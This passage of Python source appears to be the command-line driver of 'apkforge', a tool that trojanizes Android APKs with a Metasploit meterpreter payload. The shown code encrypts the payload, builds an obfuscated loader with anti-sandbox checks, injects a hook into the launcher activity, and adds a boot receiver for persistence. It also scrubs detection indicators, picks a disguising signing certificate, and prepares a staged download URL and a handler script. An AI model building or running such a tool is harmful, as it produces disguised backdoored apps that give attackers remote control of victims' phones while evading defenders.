            info(f"    package: {package}")
            info(f"    launchable activity: {chosen.raw_name} ({chosen.kind})")

            payload_dex = stage.extract_payload_dex(
                payload_apk, wd, d8=tools.d8_command([])
            )
            info(f"    payload dex: {len(payload_dex)} bytes")
            if args.no_native_libs:
                native_libs = []
                info("    native libs: skipped (--no-native-libs)")
                warn(
                    "meterpreter will not start without libmetasploit.so; "
                    "deliver it separately if the payload needs it"
                )
            else:
                native_libs = stage.copy_native_libs(payload_apk, target_src)
                if native_libs:
                    info(f"    native libs: {', '.join(native_libs)}")
                    if stage_source.staged and not args.stage_embed:
                        warn(
                            "lib/*.so still ships in the APK and is the strongest "
                            "remaining static signature; --no-native-libs removes it"
                        )
                else:
                    warn(
                        "payload APK carries no lib/*.so; if this is meterpreter its "
                        "native stage will fail to load"
                    )
            report.add_step(
                "extract payload", time.monotonic() - started, f"{len(payload_dex)} bytes"
            )

            started = time.monotonic()
            step("building loader (javac -> R8 -> dex)")
            loader_build = loader.build_loader(
                target_src,
                identity,
                stage_key,
                payload_entry,
                anti_sandbox,
                stage_source,
                wd,
                app_package=package,
                min_api=args.min_api,
                obfuscate=not args.no_obfuscate,
                tools=tools,
            )
            info(
                f"    {loader_build.dex_name}: {loader_build.dex_size} bytes, "
                f"entry {loader_build.entry_class}->{loader_build.entry_method}"
            )
            if loader_build.obfuscated:
                info(f"    R8 renamed {loader_build.renamed_classes} classes")
            report.add_step(
                "build loader",
                time.monotonic() - started,
                f"{loader_build.dex_name} ({loader_build.dex_size} bytes)",
            )

            started = time.monotonic()
            step("sealing payload")
            if embed_asset:
                asset_file, blob_len = stage.write_asset(
                    payload_dex, stage_key, identity.asset_path, target_src
                )
                info(
                    f"    assets/{identity.asset_path}: {blob_len} bytes "
                    f"(AES-256-GCM)"
                )
            else:
                info("    not embedded: the APK ships no payload")
            stage_out = (
                Path(args.stage_out).expanduser()
                if args.stage_out
                else output.with_suffix(".stage.bin")
            )
            stage.stage_file_for_serving(payload_dex, stage_key, stage_out)
            info(f"    hostable blob: {stage_out}")
            report.add_step(
                "seal payload", time.monotonic() - started, str(stage_out)
            )

            started = time.monotonic()
            step("patching manifest")
            added = manifest.merge_permissions(
                target_manifest, payload_manifest, permissions=args.permissions
            )
            if added:
                info(f"    permissions: {', '.join(added)}")
            for perm in _extra_permissions(args):
                for expanded in manifest.normalize_permission(perm):
                    if manifest.ensure_permission(target_manifest, expanded):
                        info(f"    extra permission: {expanded}")
            manifest.ensure_payload_service(
                target_manifest,
                name=loader_build.service_class,
                process=identity.process_name,
            )
            info(
                f"    service: {loader_build.service_class} "
                f"(process {identity.process_name})"
            )
            if args.persist:
                manifest.ensure_permission(
                    target_manifest, manifest.RECEIVE_BOOT_COMPLETED
                )
                manifest.ensure_boot_receiver(
                    target_manifest,
                    name=loader_build.receiver_class,
                    process=identity.process_name,
                )
                info(f"    boot receiver: {loader_build.receiver_class}")
            for change in evasion.scrub_manifest(target_manifest):
                info(f"    scrubbed: {change}")
            report.add_step(
                "patch manifest", time.monotonic() - started, identity.process_name
            )

            started = time.monotonic()
            step("injecting hook")
            class_file = smali.find_class_file(target_src, chosen.name)
            if class_file is None:
                raise BuildError(
                    f"activity class not found in smali: {chosen.name}",
                    hint="check for a split/multi-dex layout, or pass --activity",
                )
            changed = smali.inject_hook(
                class_file,
                hook_line=loader_build.hook_line(),
                marker=identity.hook_marker,
            )
            purged = stage.purge_legacy_payload(target_src)
            for path in purged:
                warn(f"removed plaintext payload left by a previous forge: {path}")
            info(
                f"    {class_file.relative_to(target_src)}: "
                f"{'hook inserted' if changed else 'hook already present'}"
            )
            report.add_step(
                "inject hook", time.monotonic() - started, chosen.name
            )

            if args.strict_ioc:
                started = time.monotonic()
                step("scanning for payload IOCs")
                hits = evasion.scan_iocs(target_src)
                if hits:
                    detail = "; ".join(f"{ioc} in {where}" for ioc, where in hits[:5])
                    raise BuildError(
                        f"payload IOCs survived into the dex: {detail}",
                        hint="re-run without --strict-ioc to ship anyway",
                    )
                info("    no known payload strings found")
                report.add_step("ioc scan", time.monotonic() - started, "clean")

            started = time.monotonic()
            step("rebuilding APK")
            _, build_warnings = rebuild(target_src, unsigned)
            warnings.extend(build_warnings)
            for warning in build_warnings:
                warn(warning)
            # After the rebuild, before alignment and signing: a build run
            # today must not date the whole archive to today.
            stamped = normalize_archive_timestamps(unsigned)
            info(f"    normalized {stamped} zip entry timestamps")
            report.add_step("rebuild", time.monotonic() - started)

            if args.no_align:
                aligned = unsigned
                info("    skipping zipalign (--no-align)")
            else:
                started = time.monotonic()
                step("aligning APK (zipalign)")
                align(unsigned, aligned)
                report.add_step("zipalign", time.monotonic() - started)

            started = time.monotonic()
            step("signing APK")
            keystore = resolve_keystore(
                args.keystore,
                args.alias,
                args.ks_pass,
                common_name=args.cert_cn or _default_cert_cn(package),
                organisation=args.cert_o,
            )
            signer, sign_warnings = sign_apk(aligned, output, keystore)
            warnings.extend(sign_warnings)
            for warning in sign_warnings:
                warn(warning)
            report.add_step(
                "sign", time.monotonic() - started, f"{signer} ({keystore.path.name})"
            )

            if signer == "jarsigner" and not args.no_align:
                started = time.monotonic()
                step("re-aligning APK after jarsigner")
                realigned = wd / "realigned.apk"
                align(output, realigned)
                shutil.copyfile(realigned, output)
                report.add_step(
                    "re-align after jarsigner", time.monotonic() - started
                )

            started = time.monotonic()
            step("verifying output")
            verification = verify_apk(
                output,
                expected_package=package,
                expected_activity=chosen.component_name or chosen.name,
                decoded_dir=target_src,
                activity_class=chosen.name,
                loader=loader_build,
                marker=identity.hook_marker,
                asset_path=identity.asset_path if embed_asset else None,
                service_name=loader_build.service_class,
                service_process=identity.process_name,
                receiver_name=loader_build.receiver_class if args.persist else None,
                expect_aligned=not args.no_align,
                hook_descriptor=loader_build.entry_descriptor,
            )
            for check in verification:
                if check.ok:
                    info(f"    [ok] {check.name}")
                else:
                    warn(f"    [FAIL] {check.name}: {check.detail}")
            if not all_ok(verification):
                failed = ", ".join(
                    check.name for check in verification if not check.ok
                )
                raise SigningError(f"post-build verification failed: {failed}")
            report.add_step("verify", time.monotonic() - started)

            started = time.monotonic()
            write_rc(handler_out, lhost, lport, args.payload)
            report.add_step("write handler", time.monotonic() - started, handler_out.name)

            report.add_artifact(output)
            report.add_artifact(handler_out)
            report.add_artifact(stage_out)
            report.warnings = warnings
            report.finish(True)
            report.write(report_out)
    except ApkforgeError as exc:
        report.warnings = warnings
        report.finish(False, str(exc))
        try:
            report.write(report_out)
        except OSError:
            pass
        raise

    print_summary(report)
    if args.json:
        print(json.dumps(report.to_dict(), indent=2))
    success(f"trojanized APK: {output}")
    success(f"stage blob: {stage_out}")
    stage_keyfile = _write_key_sidecar(stage_out, stage_key)
    info(f"stage key written to {stage_keyfile} (mode 0600)")
    success(f"handler script: {handler_out}")
    success(f"run report: {report_out}")
    if stage_source.staged:
        info(
            "the loader fetches its payload from "
            f"{', '.join(stage_source.urls)}; host the blob there"
        )
    if args.run_handler:
        return launch(handler_out)
    return 0


def _default_cert_cn(package: str) -> str:
    """A certificate name that looks like the app, not like the tool.

    `CN=apkforge` in the signer DN is a one-line detection for anyone who
    bothers to look at the certificate.
    """
    leaf = package.rsplit(".", 1)[-1]
    return leaf.replace("_", " ").title() or "Android App"


def _require_authorization(args: argparse.Namespace) -> None:
    if args.authorized:
        return
    if not interactive_allowed():
        raise AuthorizationError(
            "authorization confirmation required",
            hint="re-run with --authorized (only for systems you may test)",
        )
    print(config.AUTHORIZATION_BANNER)
    answer = input("Type AUTHORIZED to continue: ").strip()
    if answer != "AUTHORIZED":
        raise AuthorizationError("authorization not confirmed")


def _reject_payload_apk(package: str) -> None:
    """Refuse to inject a payload into a Metasploit payload APK itself."""
    if package == config.METASPLOIT_PACKAGE:
        raise InputError(
            "input APK is already a Metasploit payload "
            f"(package {config.METASPLOIT_PACKAGE})",
            hint="pass the original application APK instead",
        )


def _select_activity(
    launchables: list[manifest.Launchable],
    override: str | None,
    package: str,
) -> manifest.Launchable:
    if override:
        for candidate in launchables:
            names = {candidate.name, candidate.raw_name}
            short_names = {
                candidate.name.rsplit(".", 1)[-1],
                candidate.raw_name.rsplit(".", 1)[-1],
            }
            if override in names or override in short_names:
                return candidate

        resolved = manifest.resolve_class(package, override)
        if resolved:
            warn(
                f"--activity {override} does not match a discovered launcher; "
                "using it anyway"
            )
            return manifest.Launchable(
                name=resolved,
                raw_name=resolved,
                kind="override",
                component_name=resolved,
            )
        raise BuildError(f"could not resolve --activity {override}")

    if not launchables:
        raise BuildError(
            "no MAIN/LAUNCHER activity found",
            hint="pass --activity with the exact class name",
        )
    if len(launchables) > 1:
        names = ", ".join(candidate.raw_name for candidate in launchables)
        warn(
            f"multiple launchable activities found ({names}); "
            f"using {launchables[0].raw_name}"
        )
    return launchables[0]


def _print_plan(
    args: argparse.Namespace,
    apk: Path,
    output: Path,
    handler_out: Path,
    report_out: Path,
    mode: str,
) -> None:
    wd = "/tmp/apkforge-<timestamp>"
    keystore = args.keystore or config.DEFAULT_KEYSTORE
    extra = f" {args.msfvenom_args}" if getattr(args, "msfvenom_args", "") else ""
    plan = [
        f"msfvenom -p {args.payload} LHOST={args.lhost} "
        f"LPORT={args.lport}{extra} -o {wd}/payload.apk",
        f"apktool d -f {apk} -o {wd}/target",
        f"apktool d -f {wd}/payload.apk -o {wd}/payload",
        "# discover MAIN/LAUNCHER activity"
        + (f" (override: {args.activity})" if args.activity else ""),
        f"# add permissions ({args.permissions}; INTERNET always included)",
    ]
    if mode == "encrypted":
        plan.extend(
            [
                "# extract classes.dex from payload.apk, copy lib/*.so",
                f"# seal dex with AES-256-GCM -> assets/<random>.bin "
                f"({'embedded' if not args.stage_url or args.stage_embed else 'NOT embedded'})",
                f"# javac loader (min-api {args.min_api}) -> R8 rename -> classes2.dex",
                "# declare obfuscated service + boot receiver in a random :process",
                "# inject hook calling the obfuscated entry class",
                f"# anti-sandbox: {_anti_sandbox(args).describe()}",
            ]
        )
    else:
        plan.extend(
            [
                "# declare com.metasploit.stage.PayloadService in the :msf process",
                "# inject hook after onCreate() super call in the launchable activity",
                f"# copy {wd}/payload/smali/com/metasploit -> "
                f"{wd}/target/{args.dex_dir or 'smali'}/com/metasploit",
                "# write PayloadService.smali (starts the payload out of process)",
            ]
        )
    plan.append(f"apktool b -f {wd}/target -o {wd}/unsigned.apk")

    if which("apksigner"):
        if not args.no_align:
            plan.append(f"zipalign -p -f 4 {wd}/unsigned.apk {wd}/aligned.apk")
        plan.append(
            f"apksigner sign --ks {keystore} --ks-key-alias {args.alias} "
            f"--v1/v2/v3 --out {output} <aligned APK>"
        )
        plan.append(f"apksigner verify --print-certs {output}")
    else:
        plan.append(
            f"jarsigner -keystore {keystore} <aligned APK> {args.alias}"
            "  # v1-only fallback; apksigner not installed"
        )
        if not args.no_align:
            plan.append(
                f"zipalign -p -f 4 {output} <realigned APK>"
                "  # jarsigner breaks alignment; re-align after signing"
            )
        plan.append(f"jarsigner -verify {output}")
    plan.extend(
        [
            f"# write handler -> {handler_out}",
            f"# write report -> {report_out}",
        ]
    )

    print(f"dry-run plan (nothing executed) [stage mode: {mode}]:\n")
    for line in plan:
        print(f"  {line}")


def main(argv: list[str] | None = None) -> int:
    argv = list(sys.argv[1:] if argv is None else argv)
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        return int(args.func(args))
    except ApkforgeError as exc:
        error(str(exc))
        if exc.hint:
            hint(exc.hint)
        return exc.exit_code
    except KeyboardInterrupt:
        error("interrupted")
        return 130
    except Exception as exc:  # noqa: BLE001 - mapped to the documented exit 1
        # Not a silent catch: the type is printed, and APKFORGE_DEBUG=1 gives
        # the full traceback for a bug report.
        if os.environ.get("APKFORGE_DEBUG") == "1":
            raise
        error(f"unexpected {type(exc).__name__}: {exc}")
        hint("re-run with APKFORGE_DEBUG=1 for the traceback")
        return 1
